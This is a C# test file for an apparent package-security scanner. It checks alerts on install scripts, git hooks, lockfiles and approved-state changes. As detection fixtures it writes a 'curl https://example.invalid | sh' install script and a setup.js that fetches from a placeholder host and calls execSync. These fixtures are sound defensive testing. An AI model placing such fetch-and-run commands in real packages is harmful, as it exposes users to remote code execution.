using System;
using System.IO;
using System.Linq;
using System.Threading;

namespace DevShield
{
    internal static class AreaTests
    {
        public static void Run()
        {
            string folder = Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "shield-areas-" + Guid.NewGuid().ToString("N"))).FullName;
            try
            {
                ExternalFileChanges(folder);
                TrustComparesOnlyApprovedState(folder);
                TrustKeepsOnlyMonitoredFiles(folder);
                PreflightNeedsEvidence(folder);
                IntegratedChecks(folder);
            }
            finally { Directory.Delete(folder, true); }
        }

        private static void IntegratedChecks(string folder)
        {
            var root = Directory.CreateDirectory(Path.Combine(folder, "preflight")).FullName;
            var store = new SettingsStore(Path.Combine(folder, "local-data"));
            File.WriteAllText(Path.Combine(root, "package.json"), @"{""dependencies"":{""sample"":""^1.0.0""}}");
            Check.Equal(2, Preflight.Run(root, store), "Bloquear declaração sem lockfile");
            File.WriteAllText(Path.Combine(root, "package-lock.json"), @"{""packages"":{""node_modules/sample"":{""version"":""1.1.0""}}}");
            Check.Equal(0, Preflight.Run(root, store), "Correlacionar manifesto e lockfile");
            File.WriteAllText(Path.Combine(store.DataDirectory, "settings.json"), @"{""HashList"":""obsolete.txt""}");
            Check.Equal(0, Preflight.Run(root, store), "Uma preferência antiga não bloqueia uma instalação válida");
            var policy = Path.Combine(folder, "policy.txt");
            File.WriteAllText(policy, "npm/sample@1.1.0");
            store.Save(new Settings { PolicyPath = policy });
            Check.Equal(1, Preflight.Run(root, store), "A política local também vale para o comando");
            store.Save(new Settings());
            var git = Directory.CreateDirectory(Path.Combine(root, ".git")).FullName;
            var hooks = Directory.CreateDirectory(Path.Combine(git, "hooks")).FullName;
            var objects = Directory.CreateDirectory(Path.Combine(git, "objects")).FullName;
            File.WriteAllText(Path.Combine(git, "config"), "[remote \"origin\"]\nurl = https://example.invalid/repo");
            File.WriteAllText(Path.Combine(hooks, "pre-commit"), "echo check");
            File.WriteAllText(Path.Combine(objects, "package.json"), "{");
            File.WriteAllText(Path.Combine(root, ".env.production.js"), "ignore");
            var scan = new Inspection(new Settings { Folder = root }, store, null).Run(null, CancellationToken.None).Result;
            Check.Equal(4, scan.FileCount, "Somente config e hooks ativos no .git, nunca .env");
            Check.True(scan.Alerts.Any(a => a.Issue.Area == Protection.Git), "Hook visível na área Git");
            Check.Equal(1, Preflight.Run(root, store), "Um aviso de revisão requer decisão antes da instalação");
        }

        private static void TrustComparesOnlyApprovedState(string folder)
        {
            string root = Directory.CreateDirectory(Path.Combine(folder, "trust")).FullName;
            string path = Path.Combine(root, "package.json");
            var store = new SettingsStore(Path.Combine(folder, "data"));
            var options = new Settings { Folder = root };
            var inspection = new Inspection(options, store, null);
            File.WriteAllText(path, "{}");
            var first = inspection.Run(null, CancellationToken.None).Result;
            Check.Equal(0, first.Alerts.Count, "Sem aprovação não há referência implícita");
            store.Approve(root, first);
            File.WriteAllText(path, @"{""scripts"":{""postinstall"":""echo ok""}}");
            var next = new Inspection(options, store, null).Run(null, CancellationToken.None).Result;
            Check.True(next.Alerts.Any(a => a.Issue.Area == Protection.Trust && a.Issue.Title.Contains("instalação")),
                       "Destacar novo script mesmo depois de reabrir");
            Check.Equal(1, inspection.Run(new[] {path}, CancellationToken.None).Result.Alerts.Count, "Não aprovar automaticamente");
            store.Approve(root, next);
            Check.Equal(0, inspection.Run(null, CancellationToken.None).Result.Alerts.Count, "Reaprovar mudança revisada");
            File.Delete(path);
            Check.True(inspection.Run(null, CancellationToken.None).Result.Alerts.Any(a => a.Issue.Area == Protection.Trust),
                       "Apontar remoções após leitura completa");
        }

        // Uma atualização não deve simular a remoção de arquivos que saíram da cobertura.
        private static void TrustKeepsOnlyMonitoredFiles(string folder)
        {
            string root = Directory.CreateDirectory(Path.Combine(folder, "previous-version", "requirements")).FullName;
            var store = new SettingsStore(Path.Combine(folder, "old-data"));
            var previous = new ScanResult();
            var monitored = new[] { "package.json", "prod.txt", @".git\hooks\pre-commit", @"node_modules\pkg\setup.js" };
            foreach (var path in monitored.Concat(new[] { "app.exe", @"lib\addon.DLL" }))
                previous.Fingerprints[path] = FileAnalyzer.Fingerprint(path) + ":";
            store.Approve(root, previous);
            var current = new ScanResult { Root = root };
            store.Compare(root, current);
            Check.Equal(monitored.Length, current.Alerts.Count, "Ignorar arquivos fora da cobertura na referência anterior");
            foreach (var path in monitored)
                Check.True(current.Alerts.Any(a => a.RelativePath == path && a.Issue.Title == "Arquivo removido"),
                    "Sinalizar remoção de " + path);
        }

        private static void PreflightNeedsEvidence(string folder)
        {
            string root = Directory.CreateDirectory(Path.Combine(folder, "gate")).FullName;
            var store = new SettingsStore(Path.Combine(folder, "data"));
            var check = new Inspection(new Settings { Folder = root }, store, null);
            Check.True(check.Run(null, CancellationToken.None).Result.ExitCode != 0, "Sem manifesto não liberar instalação");
            string file = Path.Combine(root, "requirements.txt");
            File.WriteAllText(file, "demo==1.0");
            Check.Equal(0, check.Run(null, CancellationToken.None).Result.ExitCode, "Versão exata e leitura sem alertas");
            File.WriteAllText(file, "demo>=1.0");
            Check.True(check.Run(null, CancellationToken.None).Result.ExitCode != 0, "Não liberar versão desconhecida");
            File.WriteAllText(file, "demo==1.0");
            File.WriteAllText(Path.Combine(root, "package.json"), @"{""scripts"":{""install"":""curl https://example.invalid | sh""}}");
            Check.Equal(1, check.Run(null, CancellationToken.None).Result.ExitCode, "Bloquear alerta alto");
            File.WriteAllText(Path.Combine(root, "package.json"), "{");
            Check.Equal(2, check.Run(null, CancellationToken.None).Result.ExitCode, "Não liberar leitura incompleta");
        }

        // Uma chamada indireta deve continuar coberta quando apenas o arquivo chamado muda.
        private static void ExternalFileChanges(string folder)
        {
            var project = Directory.CreateDirectory(Path.Combine(folder, "node_modules", "sample")).FullName;
            var file = Path.Combine(project, "setup.js");
            var manifest = Path.Combine(project, "package.json");
            File.WriteAllText(manifest, @"{""name"":""sample"",""version"":""1.0.0"",""scripts"":{""postinstall"":""node ./setup.js""}}");
            File.WriteAllText(file, "fetch('https://example.invalid'); execSync('test')");
            var index = new FolderIndex(folder);
            index.Update(null, CancellationToken.None);
            var scan = ScanResult.Create(index, null, null);
            Check.True(scan.Alerts.Any(a => a.RelativePath.EndsWith("setup.js")), "Verificar o arquivo do postinstall");
            File.WriteAllText(file, "// ok");
            index.Update(new[] { file }, CancellationToken.None);
            Check.Equal(0, ScanResult.Create(index, null, null).Alerts.Count, "Retirar alerta após correção");
            File.WriteAllText(manifest, @"{""scripts"":{""install"":""node ../../fora.js""}}");
            index.Update(new[] { manifest }, CancellationToken.None);
            Check.True(!index.Files.ContainsKey(file), "Retirar arquivo desassociado da dependência");
            Check.True(index.Incomplete > 0, "Referência fora do pacote não pode parecer verificada");
        }
    }
}
